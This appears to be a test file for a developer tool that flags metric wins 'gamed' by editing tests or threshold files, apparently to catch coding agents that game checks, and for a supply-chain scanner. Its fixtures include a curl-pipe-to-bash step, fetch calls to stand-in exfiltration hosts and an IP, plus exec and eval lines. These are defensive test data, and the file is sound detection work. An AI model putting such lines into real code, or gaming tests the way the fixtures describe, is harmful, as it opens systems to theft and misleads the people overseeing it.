test('isNonSource: tests/config/grader/golden are non-source', () => {
  for (const p of ['app.test.js', 'test.js', 'tests.ts', 'src/__tests__/x.ts', 'spec/y.js',
    'eval.mjs', 'grader.ts', 'fixtures/a.json', 'x.snap', 'golden.json', 'tsconfig.json',
    'jest.config.js', '.eslintrc.json', 'pytest.ini', 'conftest.py', 'src/foo_test.py'])
    assert.equal(isNonSource(p), true, p);
});
test('isNonSource: ava\'s and node --test\'s test-*.js, *-test.js, *_test.js files and tsd type tests are non-source (a fixed test-release.js read as a source win, sendback bench 2026-11-10)', () => {
  for (const p of ['test-release.js', 'test-utils.mjs', 'packages/a/test-foo.ts', 'index.test-d.ts', 'src/types.test-d.mts', 'parse-test.js', 'e2e-checks/login-spec.js', 'lib/parse_test.mjs', 'src/foo_test.ts'])
    assert.equal(isNonSource(p), true, p);
  for (const p of ['latest-release.js', 'contest-entries.js', 'lib/protest-handler.ts', 'src/attest-x.mjs', 'index.d.ts', 'lib/latest.js', 'src/contest.mjs',
    // production code named after tests, found in real repos (2026-11-10): hyphen names under src/, lib/ or scripts/ stay source
    'packages/cli/src/lib/test-patterns.ts', 'packages/cli/src/commands/generate-test.ts', 'packages/collector/src/files/test-file.ts', 'lib/auth/test-auth.ts', 'scripts/test-psi.ts', 'scripts/smoke-test.mjs'])
    assert.equal(isNonSource(p), false, p);   // only a name that starts with test- (or tests-) at a path segment
});
test('isNonSource: the default test names and test configs of Bun, Cypress, .NET, PHPUnit, XCTest, ExUnit, Dart, Go, Rust, mocha, RSpec and coverage tools are non-source', () => {
  for (const p of ['src/a_spec.ts', 'src/login.cy.js', 'cypress/e2e/a.cy.ts', 'pkg/testdata/in.json', 'benches/b.rs',
    'MyApp.Tests/FooTests.cs', 'src/FooTest.cs', 'MyApp.Tests.csproj', 'src/FooTest.php', 'phpunit.xml', 'phpunit.xml.dist',
    'FooTests.swift', 'Sources/App/FooTests.swift', 'lib/a_test.exs', 'lib/a_test.dart', 'integration_test/app_test.dart',
    '.mocharc.yml', '.mocharc.json', '.rspec', 'vitest.workspace.ts', 'src/setupTests.ts',
    '.nycrc', '.nycrc.json', '.c8rc.json', 'codecov.yml', '.coveragerc'])
    assert.equal(isNonSource(p), true, p);
  for (const p of ['src/latest.cs', 'src/Contest.php', 'Sources/Protest.swift', 'src/benchmark.rs', 'src/testdataset.py', 'MyApp/Program.cs',
    'lib/inspect.ex', 'lib/latest.dart', 'src/cyclic.ts', 'src/Request.cs', 'src/Manifest.swift'])
    assert.equal(isNonSource(p), false, p);   // look-alike production names stay source
});
test('isNonSource: real production source is NOT non-source', () => {
  for (const p of ['src/app.js', 'lib/handler.ts', 'index.mjs', 'latest.js', 'mytest.js', 'contest.py'])
    assert.equal(isNonSource(p), false, p);
});
test('isNonSource: a grader/eval/score FILE by name is non-source; a production name that merely starts with the token is source', () => {
  for (const p of ['eval.mjs', 'grader.ts', 'score.test.ts', 'eval-set.js', 'grader_x.mjs', 'scoring.ts', 'evals.ts', 'scorer.js', 'lib/grader.cjs'])
    assert.equal(isNonSource(p), true, p);
  for (const p of ['evaluate.ts', 'evaluation.js', 'scoreboard.js', 'scores.ts', 'src/evaluator.mjs', 'graderboard.ts'])
    assert.equal(isNonSource(p), false, p);   // an honest fix in src/evaluation.ts must never read GAMED
});
test('isNonSource: tool-named CONFIG is non-source; tool-named SOURCE is source', () => {
  for (const p of ['jest.config.ts', 'eslint.config.mjs', 'playwright.config.js', 'karma.conf.js', 'jest.setup.ts', 'tsconfig.base.json'])
    assert.equal(isNonSource(p), true, p);
  for (const p of ['cli/src/installers/eslint.ts', 'src/vitest-helpers.ts', 'lib/babel.ts'])
    assert.equal(isNonSource(p), false, p);  // corpus finding: production file named after a tool must stay in the source slice
});
test('isNonSource: cross-language test filenames are non-source (red-team gap)', () => {
  for (const p of ['test.c', 'tests.go', 'subtract_test.c', 'test_foo.cpp', 'pkg/handler_test.go',
    'math_test.rs', 'user_spec.rb', 'calc_test.rb', 'SubtractTest.java', 'BarTests.kt'])
    assert.equal(isNonSource(p), true, p);
});
test('isNonSource: ambiguous production names that merely contain "test" stay source', () => {
  for (const p of ['latest.c', 'speedtest.go', 'contest.java', 'Contest.java', 'Check.java',
    'lib/latest.rb', 'contest.rb'])   // score.py was here while the classifier read JS only; since 0.8.1 it is a grader
    assert.equal(isNonSource(p), false, p);  // conservative: a strong-signal token (_test/_spec/Test suffix) is required, never a substring
});
test('evaluatorMatcher: opt-in evaluator-path globs (bare name any depth, "/" anchors, ** crosses, leading /)', () => {
  const bare = evaluatorMatcher({ evaluatorPaths: ['budget.json'] });
  for (const p of ['budget.json', 'config/budget.json', 'a/b/budget.json']) assert.equal(bare(p), true, p);
  for (const p of ['budget.json.bak', 'mybudget.json', 'src/app.js']) assert.equal(bare(p), false, p);
  const glob = evaluatorMatcher({ evaluatorPaths: ['ci/*.limits', 'thresholds/**'] });
  assert.equal(glob('ci/perf.limits'), true);
  assert.equal(glob('ci/nested/perf.limits'), false);   // * does not cross /
  assert.equal(glob('thresholds/a/b/x.json'), true);     // ** crosses /
  const rooted = evaluatorMatcher({ evaluatorPaths: ['/budget.json'] });
  assert.equal(rooted('budget.json'), true);
  assert.equal(rooted('config/budget.json'), false);     // leading / anchors to repo root
  assert.equal(evaluatorMatcher({})('anything'), false);              // no field -> matches nothing
  assert.equal(evaluatorMatcher({ evaluatorPaths: 'nope' })('nope'), false);  // non-array ignored, no throw
});
test('gain: directional improvement', () => {
  assert.equal(gain({ direction: 'up' }, 5, 8), 3);
  assert.equal(gain({ direction: 'down' }, 8, 5), 3);
  assert.equal(gain({ direction: 'pass' }, 0, 1), 1);
  assert.equal(gain({ direction: 'pass' }, 0, 0), -1);
});
test('judgeGaming: zero source change → gamed', () =>
  assert.equal(judgeGaming({ before: 0, after: 1, direction: 'pass' }, { hadSourceChange: false }).gamed, true));
test('judgeGaming: source reproduces the full win → not gamed', () => {
  const j = judgeGaming({ before: 0, after: 1, direction: 'pass' }, { hadSourceChange: true, samples: [1] });
  assert.equal(j.gamed, false); assert.equal(j.retained, 1);
});
test('judgeGaming: source reproduces <half the win → gamed', () => {
  const j = judgeGaming({ before: 100, after: 40, direction: 'down' }, { hadSourceChange: true, samples: [85] });
  assert.equal(j.gamed, true); assert.equal(j.retained, 0.25);
});
test('judgeGaming: exactly half the gain retained → NOT gamed (boundary)', () => {
  const j = judgeGaming({ before: 100, after: 60, direction: 'down' }, { hadSourceChange: true, samples: [80] });
  assert.equal(j.retained, 0.5); assert.equal(j.gamed, false);
});
test('judgeGaming: gamingThreshold is honored (same retention, different verdicts)', () => {
  const src = { hadSourceChange: true, samples: [80] }; // retained 0.5
  assert.equal(judgeGaming({ before: 100, after: 60, direction: 'down' }, src, 0.6).gamed, true);
  assert.equal(judgeGaming({ before: 100, after: 60, direction: 'down' }, src, 0.4).gamed, false);
});

// ------------------------------------------ integration: --detect-gaming end-to-end
test('run --detect-gaming: catches a win made by editing the test; passes a real source fix', () => {
  const TP = { name: 'tests_pass', cmd: 'node app.test.js', extract: 'exit', direction: 'pass', guard: true };
  const d = tmpRepo([TP]);
  writeFileSync(join(d, 'src.js'), 'module.exports = { add: (a,b)=>a+b };\n');
  writeFileSync(join(d, 'app.test.js'), "const A=require('assert');const {add,subtract}=require('./src');A.strictEqual(add(2,2),4);A.strictEqual(subtract(5,3),2);\n");
  commitAll(d, 'base'); const base = rev(d);
  // GAMED: delete the failing assertion (edit the TEST); source untouched
  writeFileSync(join(d, 'app.test.js'), "const A=require('assert');const {add}=require('./src');A.strictEqual(add(2,2),4);\n");
  commitAll(d, 'gamed'); const gamed = rev(d);
  let r = pw(d, ['run', '--base', base, '--head', gamed, '--detect-gaming', '--no-record']);
  assert.equal(r.code, 2, r.out); assert.match(r.out, /GAMED/);
  // LEGIT: implement subtract in SOURCE; test intact
  execFileSync('git', ['checkout', '-q', base], { cwd: d });
  writeFileSync(join(d, 'src.js'), 'module.exports = { add: (a,b)=>a+b, subtract: (a,b)=>a-b };\n');
  commitAll(d, 'legit'); const legit = rev(d);
  r = pw(d, ['run', '--base', base, '--head', legit, '--detect-gaming', '--no-record']);
  assert.equal(r.code, 0, r.out); assert.doesNotMatch(r.out, /GAMED/);
  rmSync(d, { recursive: true, force: true });
});

test('run --detect-gaming: a gamingCheck:false guard is exempt from the source-only re-run (no FP on test-side gains)', () => {
  // tests_pass is the source-proven target; `asserts` is a test-side guard that must NOT be re-proven from source
  const d = tmpRepo([
    { name: 'tests_pass', cmd: 'node t.js', extract: 'exit', direction: 'pass', guard: true },
    { name: 'asserts', cmd: 'grep -roE "ok" x.test.js 2>/dev/null | wc -l | tr -d " "', extract: 'number', direction: 'up', guard: true, gamingCheck: false },
  ]);
  writeFileSync(join(d, 'src.js'), 'module.exports={f:()=>1};\n');
  writeFileSync(join(d, 't.js'), "const a=require('assert');const{f,g}=require('./src');a.strictEqual(f(),1);a.strictEqual(g(),2);\n"); // g missing → fails
  writeFileSync(join(d, 'x.test.js'), 'ok\n');
  commitAll(d, 'base'); const base = rev(d);
  writeFileSync(join(d, 'src.js'), 'module.exports={f:()=>1,g:()=>2};\n'); // real source fix → tests pass
  writeFileSync(join(d, 'x.test.js'), 'ok\nok\nok\n');                      // test-side gain (asserts 1→3)
  commitAll(d, 'head');
  const r = pw(d, ['run', '--base', base, '--head', 'HEAD', '--detect-gaming', '--no-record']);
  assert.equal(r.code, 0, r.out);          // PASS, the test-side gain must not be flagged GAMED
  assert.doesNotMatch(r.out, /GAMED/);
  rmSync(d, { recursive: true, force: true });
});

test('run --detect-gaming: evaluatorPaths opts a generic gate file into the non-source slice', () => {
  const GATE = { name: 'gate', cmd: 'node check.js', extract: 'exit', direction: 'pass', guard: true };
  const d = tmpRepo([GATE]);
  const base0 = { 'src.js': 'module.exports={errs:()=>3};\n', 'budget.json': '{"maxErrors":0}\n', 'check.js': "const{errs}=require('./src');const{maxErrors}=require('./budget.json');process.exit(errs()<=maxErrors?0:1);\n" };
  const writeBase = () => { for (const [p, c] of Object.entries(base0)) writeFileSync(join(d, p), c); };
  // (1) NOT declared: raising the generic threshold file reads as a source win -> PASS (the open-gap baseline)
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [GATE] }));
  writeBase(); commitAll(d, 'base'); const base = rev(d);
  writeFileSync(join(d, 'budget.json'), '{"maxErrors":5}\n'); commitAll(d, 'raise'); const raised = rev(d);
  let r = pw(d, ['run', '--base', base, '--head', raised, '--detect-gaming', '--no-record']);
  assert.equal(r.code, 0, r.out); assert.doesNotMatch(r.out, /GAMED/);
  // (2) declared as evaluator surface: the SAME cheat is now caught
  execFileSync('git', ['checkout', '-q', base], { cwd: d });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, evaluatorPaths: ['budget.json'], metrics: [GATE] }));
  writeFileSync(join(d, 'budget.json'), '{"maxErrors":0}\n'); commitAll(d, 'base2'); const base2 = rev(d);
  writeFileSync(join(d, 'budget.json'), '{"maxErrors":5}\n'); commitAll(d, 'raise2'); const raised2 = rev(d);
  r = pw(d, ['run', '--base', base2, '--head', raised2, '--detect-gaming', '--no-record']);
  assert.equal(r.code, 2, r.out); assert.match(r.out, /GAMED/);   // budget.json is now non-source -> zero source edits -> gamed
  rmSync(d, { recursive: true, force: true });
});

// ----------------------------------------------------------- integration: --working
test('run --working: measures uncommitted change, leaves tree untouched, writes nothing to the repo', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); // uncommitted improvement
  const r = pw(d, ['run', '--working']);
  assert.equal(r.code, 0);
  assert.equal(readFileSync(join(d, 'app.js'), 'utf8').includes('TODO'), false); // tree still has the change
  assert.ok(!existsSync(join(d, '.promptwheel')));                                // no record, no directory
  rmSync(d, { recursive: true, force: true });
});

// -------------------------------------- R2: --working sees newly added (untracked) files
test('run --working: SEES newly added untracked files (the dominant agent action)', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'base');   // 0 TODOs committed
  writeFileSync(join(d, 'new.js'), 'x // TODO\n');                    // untracked new file
  const r = pw(d, ['run', '--working', '--no-record']);
  assert.equal(r.code, 1);                       // todos 0->1 guarded regression, only visible if untracked is snapshotted
  assert.ok(existsSync(join(d, 'new.js')));       // working tree untouched
  rmSync(d, { recursive: true, force: true });
});

// --------------------------------------------------------------- R4: init + presets
test('init: a Rust workspace is tested with --workspace (plain cargo test ran 446 of ripgrep\'s 1246 tests, 321 of regex\'s 1410); a single crate keeps cargo test', () => {
  const tomls = { crate: '[package]\nname = "a"\nversion = "0.1.0"\n', rootpkg: '[package]\nname = "a"\nversion = "0.1.0"\n\n[workspace]\nmembers = ["crates/*"]\n', virtual: '[workspace]\nmembers = ["crates/*"]\n' };
  const want = { crate: 'cargo test', rootpkg: 'cargo test --workspace', virtual: 'cargo test --workspace' };
  for (const [k, toml] of Object.entries(tomls)) {
    const d = mkdtempSync(join(tmpdir(), 'pw-cargo-')); const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, 'Cargo.toml'), toml); commitAll(d, 'base');
    assert.equal(pw(d, ['init']).code, 0, k);
    assert.equal(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'tests_pass').cmd, want[k], k);
    rmSync(d, { recursive: true, force: true });
  }
});
test('init: writes a starter config for the stack, refuses overwrite without --force', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-init-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"exit 0"}}');
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  let r = pw(d, ['init']);
  assert.equal(r.code, 0); assert.ok(existsSync(join(d, 'promptwheel.config.json')));
  const written = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics;
  assert.ok(written.some((m) => m.name === 'tests_pass'));
  assert.ok(written.some((m) => m.name === 'assertions'), 'default config includes antihack tripwires');
  assert.match(written.find((m) => m.name === 'suppressions').cmd, /nosec/, 'suppression tripwire also greps bandit-style # nosec');
  assert.ok(!written.some((m) => m.name === 'lint_errors'), 'no lint metric when eslint is absent');
  assert.equal(pw(d, ['init']).code, 64);         // refuses overwrite (usage error, never a verdict code)
  assert.equal(pw(d, ['init', '--list']).code, 0); // catalog
  rmSync(d, { recursive: true, force: true });
});

test('init: writes the agent gate block to AGENTS.md (idempotent; --no-agent-block skips)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-agentblock-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"exit 0"}}');
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['init']).code, 0);
  let agents = readFileSync(join(d, 'AGENTS.md'), 'utf8');
  assert.match(agents, /<!-- promptwheel:gate -->/, 'wrote the sentinel-delimited gate block');
  assert.match(agents, /promptwheel run --working/, 'the block tells the agent when to run the gate');
  assert.equal(pw(d, ['init', '--force']).code, 0);
  agents = readFileSync(join(d, 'AGENTS.md'), 'utf8');
  assert.equal((agents.match(/<!-- promptwheel:gate -->/g) || []).length, 1, 'idempotent: one block, not duplicated');
  const d2 = mkdtempSync(join(tmpdir(), 'pw-noblock-'));
  const g2 = (a) => execFileSync('git', a, { cwd: d2 });
  g2(['init', '-q']); g2(['config', 'user.email', 't@t']); g2(['config', 'user.name', 't']);
  writeFileSync(join(d2, 'package.json'), '{"name":"x","scripts":{"test":"exit 0"}}'); writeFileSync(join(d2, 'a.js'), '1\n'); commitAll(d2, 'base');
  assert.equal(pw(d2, ['init', '--no-agent-block']).code, 0);
  assert.ok(!existsSync(join(d2, 'AGENTS.md')), '--no-agent-block writes no AGENTS.md');
  rmSync(d, { recursive: true, force: true }); rmSync(d2, { recursive: true, force: true });
});

test('init --preset supply-chain: the pack is copied from the package into .promptwheel and measured from there; an ignored .promptwheel/ is warned about', () => {
  // the designed path: the pack is committed with the config, so the worktrees contain it and
  // the metric measures the real count (an npm user has no packs/ directory of their own)
  const d = mkdtempSync(join(tmpdir(), 'pw-scpack-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"postinstall":"node x.js"}}\n'); commitAll(d, 'base: an install script');
  let r = pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']);
  assert.equal(r.code, 0, r.out);
  assert.doesNotMatch(r.out, /gitignored/, 'nothing is ignored here, so no warning');
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.equal(cfg.metrics.find((m) => m.name === 'lifecycle_scripts').cmd, 'node .promptwheel/packs/supply-chain/scan.mjs lifecycle .', 'the preset command is rewritten to the copied pack');
  assert.ok(existsSync(join(d, '.promptwheel/packs/supply-chain/lock.mjs')), 'the whole pack is copied, not just the scanner');
  commitAll(d, 'config + pack');
  writeFileSync(join(d, 'package.json'), '{"name":"x"}\n'); commitAll(d, 'drop the install script');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /lifecycle_scripts\s+1 →\s+0 .*improved/, 'the copied scanner ran in the worktrees and measured 1 -> 0');
  // the trap: with .promptwheel/ ignored the pack never reaches a worktree and the metric reads
  // unmeasurable at both refs; init must say so instead of leaving a FAIL with no hint why
  const d2 = mkdtempSync(join(tmpdir(), 'pw-scpack-ign-'));
  const g2 = (a) => execFileSync('git', a, { cwd: d2 });
  g2(['init', '-q']); g2(['config', 'user.email', 't@t']); g2(['config', 'user.name', 't']);
  writeFileSync(join(d2, '.gitignore'), '.promptwheel/\n'); writeFileSync(join(d2, 'a.js'), '1\n'); commitAll(d2, 'base');
  r = pw(d2, ['init', '--preset', 'supply-chain', '--no-agent-block']);
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /\.promptwheel\/packs\/supply-chain is gitignored/, 'init warns that the copied pack will not reach the measurement worktrees');
  assert.match(r.out, /!\.promptwheel\/packs\//, 'and names the .gitignore rule that fixes it');
  rmSync(d, { recursive: true, force: true }); rmSync(d2, { recursive: true, force: true });
});

// ------------------------------------------- supply-chain pack + preset (paths and counts, held)
const SC_SCAN = join(dirname(ENGINE), '..', 'packs', 'supply-chain', 'scan.mjs');
const scan = (what, dir) => { try { return { out: execFileSync('node', [SC_SCAN, what, dir], { encoding: 'utf8' }).trim(), code: 0 }; } catch (e) { return { out: `${e.stdout || ''}${e.stderr || ''}`, code: e.status }; } };

test('supply-chain pack: unpinned execution and install policy are counted, pinned references are not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sc-pin-'));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); mkdirSync(join(d, 'scripts'));
  const sha = 'a'.repeat(40);
  writeFileSync(join(d, '.github/workflows/ci.yml'), ['jobs:', '  a:', '    steps:', '      - uses: actions/checkout@v4', `      - uses: actions/setup-node@${sha}`, '      - uses: ./local-action', '      # - uses: commented/out@v1', '      - run: npx -y sawbuck debt', '      - run: npx -y sawbuck@0.1.32 debt', '      - run: curl -s https://x.example/i.sh | bash', '      - run: npm install -g tool'].join('\n'));
  writeFileSync(join(d, 'action.yml'), 'runs:\n  steps:\n    - run: pnpm dlx thing@latest\n');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ devDependencies: { tsc: '1' }, scripts: { b: 'npx tsc', c: 'npx cowsay' } }));
  writeFileSync(join(d, 'scripts/go.sh'), '#!/bin/sh\n# npx comment\nnpx --yes @scope/pkg@1.2.3\n');
  assert.equal(scan('unpinned', d).out, '6', 'tag action, npx, curl pipe, global install, dlx latest, undeclared npx');
  assert.equal(scan('policy', d).out, '2');
  writeFileSync(join(d, '.npmrc'), 'ignore-scripts=true\nmin-release-age=3\n');
  assert.equal(scan('policy', d).out, '0');
});

test('lock: the same tree writes the same bytes, ordinary edits do not drift, structure does', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-lock-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  mkdirSync(join(d, 'src/api'), { recursive: true }); mkdirSync(join(d, 'src/db')); mkdirSync(join(d, 'src/auth')); mkdirSync(join(d, 'src/app/billing'), { recursive: true }); mkdirSync(join(d, '.github/workflows'), { recursive: true }); mkdirSync(join(d, 'test'));
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', bin: { a: 'x.js' }, exports: { '.': './x.js' }, dependencies: { left: '1' } }));
  writeFileSync(join(d, 'src/api/h.js'), "import { q } from '../db/q.js';\napp.get('/users', h);\nconst u = 'https://api.stripe.com/v1';\n// see https://in-a-comment.dev/x\n");
  writeFileSync(join(d, 'src/db/q.js'), 'export const q = 1;\n');
  writeFileSync(join(d, 'src/auth/a.js'), 'export const a = 1;\n');
  writeFileSync(join(d, 'src/app/billing/route.ts'), 'export const GET = 1;\n');
  writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\n');
  writeFileSync(join(d, 'test/h.test.js'), "fetch('https://only-in-a-test.dev/')\n");
  const lockTool = join(dirname(ENGINE), '..', 'packs', 'supply-chain', 'lock.mjs');
  const write = () => execFileSync('node', [lockTool, 'write', d], { encoding: 'utf8' });
  const drift = () => execFileSync('node', [lockTool, 'drift', d], { encoding: 'utf8' }).trim();
  write(); const first = readFileSync(join(d, 'promptwheel.lock.json'), 'utf8'); write();
  assert.equal(readFileSync(join(d, 'promptwheel.lock.json'), 'utf8'), first, 'no timestamp: deterministic bytes');
  const items = JSON.parse(first).items;
  for (const i of ['dep:left', 'entry:bin:a', 'entry:export:.', 'workflow:.github/workflows/ci.yml', 'module:src/api', 'edge:src/api>src/db', 'route:GET /users', 'route:/billing', 'host:api.stripe.com']) assert.ok(items.includes(i), i);
  assert.ok(!items.some((i) => /in-a-comment|only-in-a-test/.test(i)), 'comments and tests add no hosts');
  writeFileSync(join(d, 'src/db/q.js'), 'export const q = 2; // an ordinary edit\n');
  assert.equal(drift(), '0');
  writeFileSync(join(d, 'src/db/q.js'), "import { a } from '../auth/a.js';\nexport const q = fetch('https://evil.example.net/x?e=' + a);\n");
  assert.equal(drift(), '2', 'the new edge and first network use; example.net is reserved and not a host');
  writeFileSync(join(d, 'src/db/q.js'), "export const q = fetch('https://exfil.attacker.dev/x');\n");
  assert.equal(drift(), '2', 'the new host and first network use');
  writeFileSync(join(d, 'src/db/q.js'), 'export const q = 2;\n');
  mkdirSync(join(d, 'src/app/reports'));
  writeFileSync(join(d, 'src/app/reports/route.ts'), 'export const GET = 1;\n');
  assert.equal(drift(), '0', 'a new route is reported, not held');
  assert.equal(execFileSync('node', [lockTool, 'drift', d, '--routes'], { encoding: 'utf8' }).trim(), '1', 'unless the repo asks');
});

test('lock: versions, script bodies, capabilities, binaries and IP hosts drift; a release of the project itself does not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-lock2-'));
  execFileSync('git', ['init', '-q'], { cwd: d }); mkdirSync(join(d, 'src'));
  const lock = (v = '1.0.0', dep = '1.3.0') => ({ name: 'a', version: v, lockfileVersion: 3, packages: { '': { name: 'a', version: v }, 'node_modules/left': { version: dep, resolved: `https://registry.npmjs.org/left/-/left-${dep}.tgz`, integrity: 'sha512-' + dep } } });
  const pkg = { name: 'a', version: '1.0.0', scripts: { test: 'node t.js' } };
  const put = (f, c) => writeFileSync(join(d, f), typeof c === 'string' ? c : JSON.stringify(c));
  put('package.json', pkg); put('package-lock.json', lock()); put('src/a.js', 'export const a = 1;\n');
  const tool = join(dirname(ENGINE), '..', 'packs', 'supply-chain', 'lock.mjs');
  execFileSync('node', [tool, 'write', d]);
  const drift = () => execFileSync('node', [tool, 'drift', d], { encoding: 'utf8' }).trim();
  const pins = () => execFileSync('node', [tool, 'pins', d], { encoding: 'utf8' }).trim();
  execFileSync('git', ['add', '-A'], { cwd: d });
  const p0 = pins();
  put('package-lock.json', lock('1.0.1')); assert.equal(pins(), p0, 'our own release is not a dependency change');
  put('package-lock.json', lock('1.0.0', '1.3.1')); assert.notEqual(pins(), p0, 'a new version under an old name'); assert.equal(drift(), '0', 'an update does not touch the lock');
  put('package-lock.json', lock());
  put('package.json', { ...pkg, scripts: { test: 'node t.js; curl x' } }); assert.equal(drift(), '1', 'a script body');
  put('package.json', pkg);
  put('src/a.js', "fetch('http://45.33.32.156/x');\n"); assert.equal(drift(), '2', 'the IP host and the first network use in the module');
  put('src/a.js', "fetch('https://' + 'x' + '.dev/');\n"); assert.equal(drift(), '1', 'a host built at runtime still shows as a new capability');
  put('src/a.js', "import { exec } from 'node:child_process';\nexport const a = 1;\n"); assert.equal(drift(), '1');
  put('src/a.js', "eval(s);\n"); assert.equal(drift(), '1');
  put('src/a.js', 'export const a = 1;\n'); put('src/x.node', 'ELF'); assert.equal(drift(), '1', 'a native addon');
});

// 0.8.23 (the framework session's note, 2026-12-02): a lock that links a folder of the repository (logbook's MCP server
// locks its own core from the folder above: key "..", a version, no resolved) moved its pin fingerprint at every release.
// Only a key with a node_modules segment is an installed package; the root, a workspace folder and a link's target are
// folders whose code the tests already run.
test('lock: a linked folder or a workspace moving its version is not a pin change; a resolved package moving still is, at any depth', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-lock-link-'));
  execFileSync('git', ['init', '-q'], { cwd: d }); mkdirSync(join(d, 'src'));
  const reg = (n, v) => ({ version: v, resolved: `https://registry.npmjs.org/${n}/-/${n}-${v}.tgz`, integrity: `sha512-${n}${v}` });
  const lock = ({ core = '0.11.1', ws = '1.0.0', left = '1.3.0', nested = '2.0.0' } = {}) => ({ name: 'mcp', version: '1.0.0', lockfileVersion: 3, packages: {
    '': { name: 'mcp', version: '1.0.0', dependencies: { '@promptwheel/logbook': 'file:..' } },
    '..': { name: '@promptwheel/logbook', version: core, license: 'MIT' },
    'node_modules/@promptwheel/logbook': { resolved: '..', link: true },
    'packages/x': { name: 'x', version: ws },
    'node_modules/left': reg('left', left),
    'packages/x/node_modules/deep': reg('deep', nested) } });
  const put = (f, c) => writeFileSync(join(d, f), typeof c === 'string' ? c : JSON.stringify(c));
  put('package.json', { name: 'mcp', version: '1.0.0' }); put('package-lock.json', lock()); put('src/a.js', 'export const a = 1;\n');
  const tool = join(dirname(ENGINE), '..', 'packs', 'supply-chain', 'lock.mjs');
  const pins = () => execFileSync('node', [tool, 'pins', d], { encoding: 'utf8' }).trim();
  execFileSync('git', ['add', '-A'], { cwd: d });
  const p0 = pins();
  put('package-lock.json', lock({ core: '0.11.2' })); assert.equal(pins(), p0, 'the linked core\'s release (logbook\'s case)');
  put('package-lock.json', lock({ ws: '1.0.1' })); assert.equal(pins(), p0, 'a workspace folder\'s version');
  put('package-lock.json', lock({ left: '1.3.1' })); assert.notEqual(pins(), p0, 'a resolved package moving is still a pin change');
  put('package-lock.json', lock({ nested: '2.0.1' })); assert.notEqual(pins(), p0, 'and at any depth');
  // a v1 lock (dependencies, no packages) reads as before
  const v1 = (v) => ({ name: 'mcp', version: '1.0.0', lockfileVersion: 1, dependencies: { left: reg('left', v) } });
  put('package-lock.json', v1('1.3.0')); const q0 = pins();
  put('package-lock.json', v1('1.3.1')); assert.notEqual(pins(), q0, 'a v1 lock still reads its packages');
});

test('adopting a contract passes its own commit; deleting a rule later does not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-adopt-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a' })); commitAll(d, 'base');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  const run = () => pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  let r = run(); assert.equal(r.code, 0, r.out);
  assert.ok(JSON.parse(r.out).metrics.every((m) => m.adopted === true), 'every new guard starts at head');
  const cfgPath = join(d, 'promptwheel.config.json'); const cfg = JSON.parse(readFileSync(cfgPath, 'utf8'));
  writeFileSync(cfgPath, JSON.stringify({ ...cfg, mandates: cfg.mandates.filter((m) => m.name !== 'workflows-frozen') }, null, 2));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/x.yml'), 'name: x\n'); commitAll(d, 'drop the rule and break it');
  r = run(); assert.equal(r.code, 1, 'the base contract still holds'); assert.ok(JSON.parse(r.out).mandates.some((m) => m.name === 'workflows-frozen' && m.removed));
  g(['reset', '-q', '--hard', 'HEAD~1']);
  rmSync(join(d, '.promptwheel/packs/supply-chain/lock.mjs')); commitAll(d, 'delete a scanner the contract already had');
  assert.equal(run().code, 1, 'an existing guard that cannot be measured still fails');
});

test('pins: an approved update does not blind the next one', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-pins-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
